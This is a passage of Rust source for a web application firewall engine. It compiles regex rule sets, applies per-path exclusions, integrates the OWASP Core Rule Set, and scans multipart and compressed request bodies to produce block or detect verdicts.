#[derive(Default)]
struct Assessment {
    /// Accumulated anomaly score.
    score: u32,
    /// Distinct rules matched.
    matched: u32,
    /// Global index of the highest-severity rule matched — the one reported.
    top: Option<usize>,
    top_severity: Option<Severity>,
    /// Rules already counted, so the same rule matching in several decoded
    /// forms of one input contributes its score once.
    seen: Vec<usize>,
    /// Explaining rather than enforcing: every rule is evaluated, nothing is
    /// counted in the engine's statistics.
    explain: bool,
    /// The part of the request being scanned: `path`, `query`, `header:<name>`,
    /// `body`, `user-agent`, `request`.
    scanning: String,
    /// Where the reported rule matched, so a block says which part of the
    /// request it was about. A block that named only the rule left a false
    /// positive on an unlogged header impossible to diagnose.
    top_location: String,
}

/// What [`WafEngine::inspect_head`] made of a request's head.
pub enum HeadVerdict {
    /// The head blocks on its own; the body need not be read.
    Decided(WafVerdict),
    /// To be completed by [`WafEngine::inspect_rest`] on the same engine.
    Pending(WafHead),
}

/// A request's head as assessed, waiting for its body.
pub struct WafHead {
    /// CRS's transaction, phase 1 run, when CRS runs
    crs: Option<CrsTransaction>,
    assessment: Assessment,
    /// The exclusions its path matched, by index into the engine's
    excluded: Vec<usize>,
    block_mode: bool,
    threshold: u32,
}

/// One rule that matched, as reported by [`WafEngine::explain`].
#[derive(Debug, Clone, serde::Serialize)]
pub struct WafMatch {
    pub rule: String,
    pub category: &'static str,
    pub severity: &'static str,
    pub score: u32,
}

/// Every rule a request matches, and what enforcement would do with them.
#[derive(Debug, Clone, serde::Serialize)]
pub struct WafExplanation {
    pub matches: Vec<WafMatch>,
    pub score: u32,
    pub threshold: u32,
    pub mode: String,
    /// The score reaches the threshold and the engine is in block mode, or
    /// CRS denies it and CRS and the route both block.
    pub would_block: bool,
    /// What the OWASP Core Rule Set made of it, when it runs
    #[serde(skip_serializing_if = "Option::is_none")]
    pub crs: Option<WafCrsExplanation>,
}

/// CRS's part of a [`WafExplanation`].
#[derive(Debug, Clone, serde::Serialize)]
pub struct WafCrsExplanation {
    /// CRS denies the request (its anomaly score reached its threshold)
    pub denied: bool,
    /// Its inbound anomaly score at the paranoia level it blocks at
    pub score: u32,
    /// The rules that scored it
    pub rules: Vec<String>,
    /// `[waf.crs] mode`
    pub mode: String,
}

/// A body longer than this is inspected off the async worker (see
/// [`WafEngine::body_scan_is_long`]): about 3 to 7 ms of the native rules'
/// reading.
pub(crate) const LONG_BODY_SCAN: usize = 1024 * 1024;

/// The same where CRS reads the body: it runs each of its rules over every
/// argument the body holds, so cost follows the number of arguments, which a
/// 16 KiB form or JSON body already has a hundred or more of.
pub(crate) const CRS_LONG_BODY_SCAN: usize = 16 * 1024;

impl WafEngine {
    /// Whether reading a body of `len` bytes takes long enough that the worker
    /// thread's other tasks are handed over first (`block_in_place`).
    ///
    /// The native rules read some hundreds of MiB a second, so for them only a
    /// body over [`LONG_BODY_SCAN`] is long. CRS runs each of its rules over
    /// every argument a body holds (each JSON value, each form field): a
    /// discovery agent's batch of 1,000 arguments, about 150 KiB, took tens of
    /// milliseconds inline, and every other task on that worker waited, a
    /// rate-limit reply from Redis among them, which then timed out.
    pub fn body_scan_is_long(&self, len: usize) -> bool {
        len > LONG_BODY_SCAN || (self.crs.is_some() && len > CRS_LONG_BODY_SCAN)
    }

    /// Whether a request body with a content coding is decoded to be read
    /// (`waf.decode_compressed_body`), and then forwarded decoded.
    pub fn decodes_bodies(&self) -> bool {
        self.config.decode_compressed_body
    }

    /// Build a new WAF engine from config, compiling all patterns at construction time.
    pub fn new(config: &WafConfig) -> Self {
        Self::build(config, crs_layer(config, None))
    }

    fn build(config: &WafConfig, crs: Option<Arc<CrsLayer>>) -> Self {
        let mut rules: Vec<CompiledRule> = Vec::new();
        let mut payload_pats: Vec<&str> = Vec::new();
        let mut payload_map: Vec<usize> = Vec::new();
        let mut path_pats: Vec<&str> = Vec::new();
        let mut path_map: Vec<usize> = Vec::new();
        let mut ua_pats: Vec<&str> = Vec::new();
        let mut ua_map: Vec<usize> = Vec::new();

        for def in PAYLOAD_RULES.iter().chain(PATH_RULES).chain(UA_RULES) {
            let idx = rules.len();
            rules.push(CompiledRule {
                id: def.id.to_string(),
                category: def.category,
                severity: def.severity,
            });
            // A disabled category keeps its metadata slot — so rule indices and
            // therefore metric series stay stable across config changes — but
            // contributes no pattern to match against.
            if !def.category.enabled(config) {
                continue;
            }
            match def.scope {
                Scope::Payload => push_pattern(
                    def.pattern,
                    idx,
                    &mut payload_pats,
                    &mut payload_map,
                    def.id,
                ),
                Scope::Path => {
                    push_pattern(def.pattern, idx, &mut path_pats, &mut path_map, def.id);
                }
                Scope::UserAgent => {
                    push_pattern(def.pattern, idx, &mut ua_pats, &mut ua_map, def.id);
                }
            }
        }

        let ua_meta_base = rules.len();
        for (id, severity) in UA_META_RULES {
            rules.push(CompiledRule {
                id: (*id).to_string(),
                category: Category::BadBotUa,
                severity: *severity,
            });
        }

        let byte_sig_base = rules.len();
        for (id, severity, _) in BYTE_SIGNATURES {
            rules.push(CompiledRule {
                id: (*id).to_string(),
                category: Category::Deserialization,
                severity: *severity,
            });
        }

        let anomaly_base = rules.len();
        for (id, severity, _) in ANOMALY_RULES {
            rules.push(CompiledRule {
                id: (*id).to_string(),
                category: Category::Anomaly,
                severity: *severity,
            });
        }

        // Custom operator patterns are appended last so that adding one cannot
        // renumber a built-in rule.
        for (n, pattern) in config.custom_patterns.iter().enumerate() {
            let id = format!("PQW-CUSTOM-{:03}", n + 1);
            let idx = rules.len();
            let before = payload_map.len();
            push_pattern(pattern, idx, &mut payload_pats, &mut payload_map, &id);
            if payload_map.len() > before {
                rules.push(CompiledRule {
                    id,
                    category: Category::Custom,
                    severity: Severity::High,
                });
            }
        }

        let payload_set = build_set(&payload_pats, "payload");
        let path_set = build_set(&path_pats, "path");
        let ua_set = build_set(&ua_pats, "user-agent");

        let exclusions: Vec<CompiledExclusion> = config
            .exclusions
            .iter()
            .filter_map(|e| {
                let path = Regex::new(&e.path)
                    .map_err(|err| {
                        tracing::warn!("Invalid waf.exclusions path pattern '{}': {}", e.path, err);
                    })
                    .ok()?;
                // An exclusion whose host pattern does not compile is not
                // applied anywhere, rather than everywhere
                let host = match e.host.as_deref().map(Regex::new) {
                    None => None,
                    Some(Ok(host)) => Some(host),
                    Some(Err(err)) => {
                        tracing::warn!(
                            "Invalid waf.exclusions host pattern '{}': {}",
                            e.host.as_deref().unwrap_or_default(),
                            err
                        );
                        return None;
                    }
                };
                // An argument name that is empty or not printable names no
                // argument: the exclusion is not applied anywhere
                if e.args.iter().any(|n| {
                    n.is_empty() || n.len() > 128 || !n.chars().all(|c| c.is_ascii_graphic())
                }) {
                    tracing::warn!(
                        "Invalid waf.exclusions args {:?}: each a printable name",
                        e.args
                    );
                    return None;
                }
                Some(CompiledExclusion {
                    path,
                    host,
                    rules: e.rules.clone(),
                    categories: e.categories.clone(),
                    args: e.args.clone(),
                })
            })
            .collect();

        let stats = WafStats::new(rules.len());
        let programmatic_client = rules
            .iter()
            .map(|r| PROGRAMMATIC_CLIENT_UA_RULES.contains(&r.id.as_str()))
            .collect();

        tracing::info!(
            "WAF engine compiled: {} rules ({} payload, {} path, {} user-agent), threshold {}, mode {}, {} exclusion(s)",
            rules.len(),
            payload_set.len(),
            path_set.len(),
            ua_set.len(),
            config.anomaly_threshold,
            config.mode,
            exclusions.len(),
        );

        Self {
            rules,
            payload_set,
            payload_map,
            path_set,
            path_map,
            ua_set,
            ua_map,
            ua_meta_base,
            programmatic_client,
            byte_sig_base,
            anomaly_base,
            exclusions,
            stats,
            config: config.clone(),
            crs,
        }
    }

    /// The engine for `config`, continuing `previous`'s counters.
    ///
    /// A config reload rebuilds the engine, and the counters are Prometheus
    /// counters: starting them again from zero would read as a reset on every
    /// reload. Totals carry over; per-rule hits carry over by rule identifier,
    /// since `custom_patterns` can add or remove rules and move indices.
    pub fn with_counters_from(config: &WafConfig, previous: &WafEngine) -> Self {
        let engine = Self::build(config, crs_layer(config, previous.crs.as_ref()));
        let carry = |to: &AtomicU64, from: &AtomicU64| {
            to.store(from.load(Ordering::Relaxed), Ordering::Relaxed);
        };
        carry(&engine.stats.inspected, &previous.stats.inspected);
        carry(&engine.stats.allowed, &previous.stats.allowed);
        carry(&engine.stats.blocked, &previous.stats.blocked);
        carry(&engine.stats.detected, &previous.stats.detected);
        let old_index: std::collections::HashMap<&str, usize> = previous
            .rules
            .iter()
            .enumerate()
            .map(|(i, r)| (r.id.as_str(), i))
            .collect();
        for (i, rule) in engine.rules.iter().enumerate() {
            if let Some(&j) = old_index.get(rule.id.as_str()) {
                carry(&engine.stats.per_rule[i], &previous.stats.per_rule[j]);
            }
        }
        if let (Ok(mut to), Ok(from)) = (
            engine.stats.crs_rules.lock(),
            previous.stats.crs_rules.lock(),
        ) {
            to.clone_from(&from);
        }
        engine
    }

    /// The configuration this engine was compiled from.
    pub fn config(&self) -> &WafConfig {
        &self.config
    }

    /// Whether the CRS rules this engine runs are the ones on disk: true
    /// when it runs none and none are configured, false once a file behind
    /// the entry has changed (an exclusion edited, a release installed) or
    /// a configured rule set is not loaded. A reload whose `[waf]` is
    /// unchanged rebuilds the engine when this is false.
    pub fn crs_current(&self) -> bool {
        match &self.crs {
            Some(layer) => layer.unchanged(&self.config.crs.entry),
            None => !(self.config.enabled && self.config.crs.enabled),
        }
    }

    /// Whether a configured CRS rule set did not load: the engine runs the
    /// native rules alone (the load's error is logged). `--validate`
    /// refuses such a configuration, which would otherwise pass.
    #[must_use]
    pub fn crs_missing(&self) -> bool {
        self.crs.is_none() && self.config.enabled && self.config.crs.enabled
    }

    /// Counters for the metrics endpoint.
    pub fn stats(&self) -> WafStatsSnapshot {
        let rules = self
            .stats
            .per_rule
            .iter()
            .enumerate()
            .filter_map(|(i, c)| {
                let hits = c.load(Ordering::Relaxed);
                (hits > 0).then(|| WafRuleStat {
                    id: self.rules[i].id.clone(),
                    category: self.rules[i].category.as_str(),
                    severity: self.rules[i].severity.as_str(),
                    hits,
                })
            })
            .chain(
                self.stats
                    .crs_rules
                    .lock()
                    .map(|m| m.clone())
                    .unwrap_or_default()
                    .into_iter()
                    .map(|(id, hits)| WafRuleStat {
                        id,
                        category: "crs",
                        severity: "crs",
                        hits,
                    }),
            )
            .collect();
        WafStatsSnapshot {
            inspected: self.stats.inspected.load(Ordering::Relaxed),
            allowed: self.stats.allowed.load(Ordering::Relaxed),
            blocked: self.stats.blocked.load(Ordering::Relaxed),
            detected: self.stats.detected.load(Ordering::Relaxed),
            rules,
        }
    }

    /// Number of compiled rules, including disabled categories.
    pub fn rule_count(&self) -> usize {
        self.rules.len()
    }
}

/// The CRS rule set `config` runs: `previous`'s when its files are unchanged
/// (a reload need not compile the same rules again), else loaded anew. A
/// rule set that fails to load is logged; a reload then keeps `previous`'s.
fn crs_layer(config: &WafConfig, previous: Option<&Arc<CrsLayer>>) -> Option<Arc<CrsLayer>> {
    if !(config.enabled && config.crs.enabled) {
        return None;
    }
    if let Some(p) = previous.filter(|p| p.unchanged(&config.crs.entry)) {
        return Some(Arc::clone(p));
    }
    match CrsLayer::load(&config.crs.entry) {
        Ok(layer) => {
            tracing::info!(
                rules = layer.rule_count(),
                entry = %config.crs.entry,
                mode = %config.crs.mode,
                "OWASP CRS loaded"
            );
            Some(Arc::new(layer))
        }
        Err(e) => {
            tracing::error!("{e}: CRS not reloaded");
            previous.cloned()
        }
    }
}

/// A query split around the arguments `lifted` names: the rest of the query
/// as sent, and each named argument's (decoded name, value as sent).
fn split_query(query: &str, lifted: impl Fn(&str) -> bool) -> (String, Vec<(String, &str)>) {
    let mut kept: Vec<&str> = Vec::new();
    let mut out: Vec<(String, &str)> = Vec::new();
    for part in query.split('&').filter(|p| !p.is_empty()) {
        let (raw_name, value) = part.split_once('=').unwrap_or((part, ""));
        let name = percent_encoding::percent_decode_str(&raw_name.replace('+', " "))
            .decode_utf8_lossy()
            .into_owned();
        if lifted(&name) {
            out.push((name, value));
        } else {
            kept.push(part);
        }
    }
    (kept.join("&"), out)
}

/// A request's head as CRS reads it.
fn crs_head<'a>(req: &WafRequest<'a>) -> CrsHead<'a> {
    CrsHead {
        method: req.method,
        path: req.path,
        query: req.query,
        version: req.version,
        authority: req.authority,
        headers: req.headers,
        skip_scanner_rules: req.skip_bot_ua_check,
    }
}

/// Compile a validated pattern list into a `RegexSet`.
///
/// Patterns reaching here have already been accepted by `Regex::new` in
/// [`push_pattern`], so the only remaining failure is the set exceeding the
/// compiled-program size limit; the limit is raised well past what this ruleset
/// needs, and a failure is loud rather than silent.
/// Decompress a request body far enough to inspect it, capped at `max_out`
/// bytes so a compression bomb cannot exhaust memory.
///
/// Returns `None` for an unrecognised or `identity` encoding, or when
/// decompression fails (malformed stream) — the caller then relies on the raw
/// scan. Only the first token of a comma-separated `Content-Encoding` list is
/// honoured, which is what matters for the common single-encoding case; a
/// multi-layer encoding falls through to the raw scan rather than being
/// recursively unwrapped.
/// Find the first occurrence of `needle` in `hay`.
fn find_sub(hay: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || hay.len() < needle.len() {
        return None;
    }
    hay.windows(needle.len()).position(|w| w == needle)
}

/// Whether a Content-Type names a binary media type: one whose body is
/// bytes, not text, and which no text rule can read. Only types that are
/// binary by definition: an unknown or absent type is scanned as text.
fn is_binary_media_type(content_type: &str) -> bool {
    let essence = content_type
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    let Some((top, sub)) = essence.split_once('/') else {
        return false;
    };
    match top {
        "image" | "audio" | "video" | "font" => true,
        "application" => {
            matches!(
                sub,
                "octet-stream"
                    | "dns-message"
                    | "pdf"
                    | "zip"
                    | "gzip"
                    | "x-gzip"
                    | "zstd"
                    | "x-tar"
                    | "x-bzip2"
                    | "x-xz"
                    | "x-7z-compressed"
                    | "wasm"
                    | "cbor"
                    | "msgpack"
                    | "x-msgpack"
                    | "protobuf"
                    | "x-protobuf"
                    | "vnd.google.protobuf"
                    | "ocsp-request"
                    | "timestamp-query"
                    | "pkcs10"
                    | "pkix-cert"
                    | "pkcs7-mime"
                    | "ogg"
            ) || sub.starts_with("grpc")
                || sub.starts_with("vnd.openxmlformats-officedocument.")
                || sub.starts_with("vnd.oasis.opendocument.")
        }
        _ => false,
    }
}

/// Pull the boundary token out of a `multipart/*` Content-Type value.
fn multipart_boundary(content_type: &str) -> Option<String> {
    let ct = content_type.trim();
    if ct.len() < 10 || !ct[..10].eq_ignore_ascii_case("multipart/") {
        return None;
    }
    for param in ct.split(';').skip(1) {
        if let Some((k, v)) = param.split_once('=') {
            if k.trim().eq_ignore_ascii_case("boundary") {
                let v = v.trim().trim_matches('"');
                if !v.is_empty() {
                    return Some(v.to_string());
                }
            }
        }
    }
    None
}

/// Whether a part's declared media type is text worth running regex rules over.
fn is_text_media_type(ct: &str) -> bool {
    let base = ct
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    base.starts_with("text/")
        || base.ends_with("+json")
        || base.ends_with("+xml")
        || matches!(
            base.as_str(),
            "application/json"
                | "application/xml"
                | "application/javascript"
                | "application/x-javascript"
                | "application/ecmascript"
                | "application/x-www-form-urlencoded"
                | "application/graphql"
        )
}

/// Build the scannable view of a `multipart/form-data` body.
///
/// A file part's payload is opaque bytes to this proxy: a PDF, a DOCX, a JPEG.
/// Running text injection rules over it matches on coincidence, not intent —
/// a DEFLATE stream inside a DOCX trips the shell-metacharacter and JNDI
/// patterns, and any 0x00 trips the null-byte traversal rule. Those are the
/// same false positives already called out for compressed bodies above.
///
/// What stays in scope: every part's headers — the field name and the filename
/// are attacker-controlled text and a real injection vector — plus the payload
/// of ordinary form fields and of file parts that declare a text media type.
/// Byte-signature detection is unaffected; it runs on the raw body separately.
fn multipart_text_view(body: &[u8], boundary: &str) -> Vec<u8> {
    let delim_owned = format!("--{}", boundary);
    let delim = delim_owned.as_bytes();
    let mut out: Vec<u8> = Vec::with_capacity(body.len().min(8192));

    // A body that does not carry the boundary it declares is not parts this
    // view can name: it is scanned whole, as text, rather than not at all
    let mut rest = match find_delimiter(body, delim) {
        Some(i) => &body[i + delim.len()..],
        None => return body.to_vec(),
    };

    loop {
        let (part, next) = match find_delimiter(rest, delim) {
            Some(i) => (&rest[..i], &rest[i + delim.len()..]),
            None => (rest, &rest[rest.len()..]),
        };

        let (headers, payload) = match find_sub(part, b"\r\n\r\n") {
            Some(i) => (&part[..i], &part[i + 4..]),
            None => match find_sub(part, b"\n\n") {
                Some(i) => (&part[..i], &part[i + 2..]),
                None => (part, &part[part.len()..]),
            },
        };

        out.extend_from_slice(headers);
        out.push(b'\n');

        let head = String::from_utf8_lossy(headers);
        let mut is_file = false;
        let mut part_ct: Option<String> = None;
        for line in head.lines() {
            let line = line.trim();
            if let Some((name, value)) = line.split_once(':') {
                if name.trim().eq_ignore_ascii_case("content-disposition") {
                    is_file = disposition_names_a_file(value);
                } else if name.trim().eq_ignore_ascii_case("content-type") {
                    part_ct = Some(value.trim().to_ascii_lowercase());
                }
            }
        }

        if !is_file || part_ct.as_deref().map(is_text_media_type).unwrap_or(false) {
            out.extend_from_slice(payload);
            out.push(b'\n');
        }

        if next.is_empty() || next.starts_with(b"--") {
            break;
        }
        rest = next;
    }
    out
}

/// Where `delim` begins a line of `hay`: at its start, or after a line
/// feed. RFC 2046 section 5.1.1 has a boundary delimiter begin a line; one
/// inside a line is the part's content, as a multipart parser reads it.
fn find_delimiter(hay: &[u8], delim: &[u8]) -> Option<usize> {
    let mut from = 0;
    while let Some(i) = find_sub(&hay[from..], delim) {
        let at = from + i;
        if at == 0 || hay[at - 1] == b'\n' {
            return Some(at);
        }
        from = at + 1;
    }
    None
}

/// Whether a Content-Disposition value names a file: a `filename` (or
/// RFC 2231 `filename*`) parameter, read as a parameter, not as text that
/// happens to appear in another parameter's quoted value.
fn disposition_names_a_file(value: &str) -> bool {
    let mut in_quotes = false;
    let mut escaped = false;
    let mut start = 0;
    let bytes = value.as_bytes();
    let mut params: Vec<&str> = Vec::new();
    for (i, &b) in bytes.iter().enumerate() {
        if escaped {
            escaped = false;
            continue;
        }
        match b {
            b'\\' if in_quotes => escaped = true,
            b'"' => in_quotes = !in_quotes,
            b';' if !in_quotes => {
                params.push(&value[start..i]);
                start = i + 1;
            }
            _ => {}
        }
    }
    params.push(&value[start..]);
    params.iter().skip(1).any(|p| {
        p.split_once('=').is_some_and(|(name, _)| {
            let name = name.trim();
            name.eq_ignore_ascii_case("filename") || name.eq_ignore_ascii_case("filename*")
        })
    })
}

/// The length of text a body is matched in at a time.
const BODY_WINDOW: usize = 64 * 1024;

/// How much of the window before it each window repeats: more than any
/// payload a rule describes is long.
const BODY_WINDOW_OVERLAP: usize = 8 * 1024;

fn decompress_bounded(body: &[u8], encoding: &str, max_out: usize) -> Option<Vec<u8>> {
    // Every coding, the last applied decoded first (RFC 9110 section
    // 8.4.1), each within max_out; None when any is one there is no
    // decoder for, or there are more than a body may carry
    let codings = crate::request_encoding::codings(encoding);
    if codings.is_empty() || codings.len() > 4 {
        return None;
    }
    let mut current: Option<Vec<u8>> = None;
    for coding in codings.iter().rev() {
        let input = current.as_deref().unwrap_or(body);
        current = Some(decompress_one(input, coding, max_out)?);
    }
    current
}

/// `body` decoded from one `coding`, read through a limiter so the output
/// can never exceed `max_out`.
fn decompress_one(body: &[u8], enc: &str, max_out: usize) -> Option<Vec<u8>> {
    use std::io::Read;

    // A bounded reader over the input, decoded by the matching decoder, read
    // through a `take(max_out)` limiter so output can never exceed the cap.
    let mut out = Vec::new();
    let limit = max_out as u64;
    let result = match enc {
        "gzip" | "x-gzip" => flate2::read::GzDecoder::new(body)
            .take(limit)
            .read_to_end(&mut out),
        "deflate" | "x-deflate" => flate2::read::ZlibDecoder::new(body)
            .take(limit)
            .read_to_end(&mut out),
        "br" => brotli::Decompressor::new(body, 4096)
            .take(limit)
            .read_to_end(&mut out),
        "zstd" => match zstd::stream::read::Decoder::new(body) {
            Ok(d) => d.take(limit).read_to_end(&mut out),
            Err(e) => Err(e),
        },
        _ => return None, // identity / unknown — nothing to do
    };

    match result {
        // A clean EOF, or a stream that filled the cap (which read_to_end sees
        // as EOF on the limited reader): inspect what we have either way.
        Ok(_) => Some(out),
        // Truncated/corrupt stream: keep whatever decoded before the error, so a
        // deliberately-broken tail cannot hide a payload in the good prefix.
        Err(_) if !out.is_empty() => Some(out),
        Err(_) => None,
    }
}

fn build_set(patterns: &[&str], scope: &str) -> RegexSet {
    RegexSetBuilder::new(patterns)
        .size_limit(32 * 1024 * 1024)
        .build()
        .unwrap_or_else(|e| {
            tracing::error!(
                "WAF {} rule set failed to compile ({}) — this scope will not match anything",
                scope,
                e
            );
            RegexSet::empty()
        })
}

/// Push a pattern into a scope's parallel `(patterns, rule index)` arrays,
/// rejecting it if it does not compile.
///
/// Validating here rather than at set-build time is what keeps the arrays in
/// step: a pattern dropped later would shift every subsequent set index off its
/// rule and mislabel every match after it.
fn push_pattern<'a>(
    pattern: &'a str,
    rule_idx: usize,
    pats: &mut Vec<&'a str>,
    map: &mut Vec<usize>,
    id: &str,
) {
    match Regex::new(pattern) {
        Ok(_) => {
            pats.push(pattern);
            map.push(rule_idx);
        }
        Err(e) => tracing::error!("WAF rule {} failed to compile: {}", id, e),
    }
}

/// Which categories a particular target is allowed to trigger.
///
/// Two categories are meaningful in some places and pure noise in others:
/// SSRF patterns describe exactly what a proxy hop header legitimately
/// contains, and CRLF-injection patterns match every body that uses CRLF line
/// endings — which is every multipart form.
#[derive(Clone, Copy)]
struct Filter {
    ssrf: bool,
    crlf: bool,
}

impl Filter {
    const ALL: Filter = Filter {
        ssrf: true,
        crlf: true,
    };
    const NO_SSRF: Filter = Filter {
        ssrf: false,
        crlf: true,
    };
    const BODY: Filter = Filter {
        ssrf: true,
        crlf: false,
    };

    fn allows(self, category: Category) -> bool {
        match category {
            Category::Ssrf => self.ssrf,
            Category::CrlfInjection => self.crlf,
            _ => true,
        }
    }
}

impl WafEngine {
    /// Inspect a request and return a WAF verdict.
    pub fn inspect(&self, req: &WafRequest<'_>) -> WafVerdict {
        self.stats.inspected.fetch_add(1, Ordering::Relaxed);

        let block_mode = req
            .mode_override
            .map_or(self.config.mode == "block", |m| m == "block");
        let threshold = self.config.anomaly_threshold.max(1);
        let a = self.assess(req, threshold, false);
        let native = self.verdict(&a, block_mode, threshold, req.path);
        match &self.crs {
            Some(crs) if !matches!(native, WafVerdict::Block { .. }) => {
                let mut t = crs.head(&crs_head(req));
                crs.body(&mut t, self.crs_body(req).as_deref());
                self.with_crs(native, &t.outcome(), block_mode, req.path)
            }
            _ => native,
        }
    }

    /// The head of a request whose body is still to come: everything but the
    /// body, counted as one request. A head that blocks on its own is
    /// decided now, so its body is never read; otherwise its assessment is
    /// carried, as [`WafHead`], into [`Self::inspect_rest`], which adds the
    /// body to it. One request is assessed once, with one score, one set of
    /// exclusions (its head's path) and one verdict.
    pub fn inspect_head(&self, req: &WafRequest<'_>) -> HeadVerdict {
        self.stats.inspected.fetch_add(1, Ordering::Relaxed);
        let block_mode = req
            .mode_override
            .map_or(self.config.mode == "block", |m| m == "block");
        let threshold = self.config.anomaly_threshold.max(1);
        let excluded = self.exclusions_for(req);
        let mut a = Assessment::default();
        self.assess_head(&mut a, req, &self.exclusion_refs(&excluded), threshold);
        if block_mode && a.score >= threshold {
            return HeadVerdict::Decided(self.verdict(&a, block_mode, threshold, req.path));
        }
        let crs = self.crs.as_ref().map(|crs| crs.head(&crs_head(req)));
        if let Some(t) = crs
            .as_ref()
            .filter(|t| t.denied() && self.crs_blocks(block_mode))
        {
            // CRS denies on the head alone: decided now, the body never read
            let native = self.verdict(&a, block_mode, threshold, req.path);
            return HeadVerdict::Decided(self.with_crs(native, &t.outcome(), block_mode, req.path));
        }
        HeadVerdict::Pending(WafHead {
            crs,
            assessment: a,
            excluded,
            block_mode,
            threshold,
        })
    }

    /// The verdict on a request whose head [`Self::inspect_head`] left
    /// pending: its body (`req.body`) added to what its head scored, or with
    /// no body, the head's assessment as it stands.
    pub fn inspect_rest(&self, head: WafHead, req: &WafRequest<'_>) -> WafVerdict {
        let WafHead {
            crs: t,
            assessment: mut a,
            excluded,
            block_mode,
            threshold,
        } = head;
        self.assess_body(&mut a, req, &self.exclusion_refs(&excluded), threshold);
        let native = self.verdict(&a, block_mode, threshold, req.path);
        match (&self.crs, t) {
            (Some(crs), Some(mut t)) if !matches!(native, WafVerdict::Block { .. }) => {
                crs.body(&mut t, self.crs_body(req).as_deref());
                self.with_crs(native, &t.outcome(), block_mode, req.path)
            }
            _ => native,
        }
    }

    /// The verdict on a request whose head was left pending and whose body
    /// was never read (it ended first): the head's assessment as it stands.
    pub fn conclude(&self, head: WafHead, path: &str) -> WafVerdict {
        let native = self.verdict(&head.assessment, head.block_mode, head.threshold, path);
        match (&self.crs, head.crs) {
            (Some(crs), Some(mut t)) if !matches!(native, WafVerdict::Block { .. }) => {
                crs.body(&mut t, None);
                self.with_crs(native, &t.outcome(), head.block_mode, path)
            }
            _ => native,
        }
    }

    /// CRS's denials block: its own `mode` and the route's both block.
    fn crs_blocks(&self, block_mode: bool) -> bool {
        block_mode && self.config.crs.mode == "block"
    }

    /// The body CRS reads: decoded when the native rules would decode it, and
    /// none when it is incomplete or cannot be decoded. CRS parses a form,
    /// JSON or multipart body whole, and denies one that does not parse
    /// (200002, 200003), so a body shorter than the length its head declares
    /// is judged on its head and URI alone.
    ///
    /// The body every caller hands over is whole, however it was framed:
    /// with a Content-Length, chunked, an HTTP/2 or HTTP/3 body without a
    /// length, a WebTransport message. Its length says nothing about whether
    /// it is whole; only a Content-Length longer than it does.
    fn crs_body<'r>(&self, req: &WafRequest<'r>) -> Option<std::borrow::Cow<'r, [u8]>> {
        let body = req.body.filter(|b| !b.is_empty())?;
        let declared = req
            .headers
            .get(http::header::CONTENT_LENGTH)
            .and_then(|v| v.to_str().ok())
            .and_then(|v| v.trim().parse::<usize>().ok());
        if declared.is_some_and(|n| n > body.len()) {
            return None;
        }
        // Every Content-Encoding line, as one list; identity is no coding
        let encoding = crate::request_encoding::content_encoding(req.headers)
            .filter(|e| !crate::request_encoding::codings(e).is_empty());
        match encoding {
            None => Some(std::borrow::Cow::Borrowed(body)),
            Some(enc) if self.config.decode_compressed_body => {
                decompress_bounded(body, &enc, self.config.max_decompressed_body_bytes)
                    .map(std::borrow::Cow::Owned)
            }
            Some(_) => None,
        }
    }

    /// The native verdict with CRS's: CRS's denial decides when the native
    /// rules do not block, as a block when CRS blocks and a detection when it
    /// only reports. Named `crs:<rule>+<rule>` by the rules that scored it.
    fn with_crs(
        &self,
        native: WafVerdict,
        o: &CrsOutcome,
        block_mode: bool,
        path: &str,
    ) -> WafVerdict {
        if !o.denied || matches!(native, WafVerdict::Block { .. }) {
            return native;
        }
        if let Ok(mut m) = self.stats.crs_rules.lock() {
            for id in &o.rules {
                *m.entry(id.clone()).or_default() += 1;
            }
        }
        match native {
            WafVerdict::Allow => {
                self.stats.allowed.fetch_sub(1, Ordering::Relaxed);
            }
            WafVerdict::Detect { .. } => {
                self.stats.detected.fetch_sub(1, Ordering::Relaxed);
            }
            WafVerdict::Block { .. } => {}
        }
        let rule = if o.rules.is_empty() {
            "crs:949110".to_string()
        } else {
            format!("crs:{}", o.rules.join("+"))
        };
        let severity = if o.score >= 10 {
            Severity::Critical
        } else {
            Severity::High
        };
        let matched = u32::try_from(o.rules.len()).unwrap_or(u32::MAX);
        // Where it matched, for the log and the audit: what an exclusion
        // names, and for a body CRS could not read, why not (the engine's
        // own words, REQBODY_ERROR_MSG)
        let mut location = if o.variables.is_empty() {
            "crs".to_string()
        } else {
            format!("crs {}", o.variables.join(","))
        };
        if let Some(why) = &o.body_error {
            location.push_str(&format!(" ({why})"));
        }
        if self.crs_blocks(block_mode) {
            self.stats.blocked.fetch_add(1, Ordering::Relaxed);
            WafVerdict::Block {
                rule,
                severity,
                score: o.score,
                matched,
                location,
                audit: o.audit,
            }
        } else {
            debug!(
                "CRS would deny: rule={} score={} path={}",
                rule, o.score, path
            );
            self.stats.detected.fetch_add(1, Ordering::Relaxed);
            WafVerdict::Detect {
                rule,
                severity,
                score: o.score,
                matched,
                location,
                audit: o.audit,
            }
        }
    }

    /// Every rule the request matches, without stopping at the threshold and
    /// without touching the statistics: the same evaluation `inspect`
    /// enforces, run to completion for an operator or an analysis.
    pub fn explain(&self, req: &WafRequest<'_>) -> WafExplanation {
        let mode = req
            .mode_override
            .unwrap_or(self.config.mode.as_str())
            .to_string();
        let threshold = self.config.anomaly_threshold.max(1);
        let a = self.assess(req, u32::MAX, true);
        let matches = a
            .seen
            .iter()
            .map(|&idx| {
                let r = &self.rules[idx];
                WafMatch {
                    rule: r.id.clone(),
                    category: r.category.as_str(),
                    severity: r.severity.as_str(),
                    score: r.severity.score(),
                }
            })
            .collect();
        let crs = self.crs.as_ref().map(|crs| {
            let mut t = crs.head(&crs_head(req));
            crs.body(&mut t, self.crs_body(req).as_deref());
            let o = t.outcome();
            WafCrsExplanation {
                denied: o.denied,
                score: o.score,
                rules: o.rules,
                mode: self.config.crs.mode.clone(),
            }
        });
        let crs_blocks = crs
            .as_ref()
            .is_some_and(|c| c.denied && c.mode == "block" && mode == "block");
        WafExplanation {
            matches,
            score: a.score,
            threshold,
            would_block: (a.score >= threshold && mode == "block") || crs_blocks,
            mode,
            crs,
        }
    }

    /// Run the rules over a request. Scanning stops once the score reaches
    /// `threshold`; `explain` passes `u32::MAX` so every rule is evaluated.
    fn assess(&self, req: &WafRequest<'_>, threshold: u32, explain: bool) -> Assessment {
        let excluded = self.exclusions_for(req);
        let excluded = self.exclusion_refs(&excluded);
        let mut a = Assessment {
            explain,
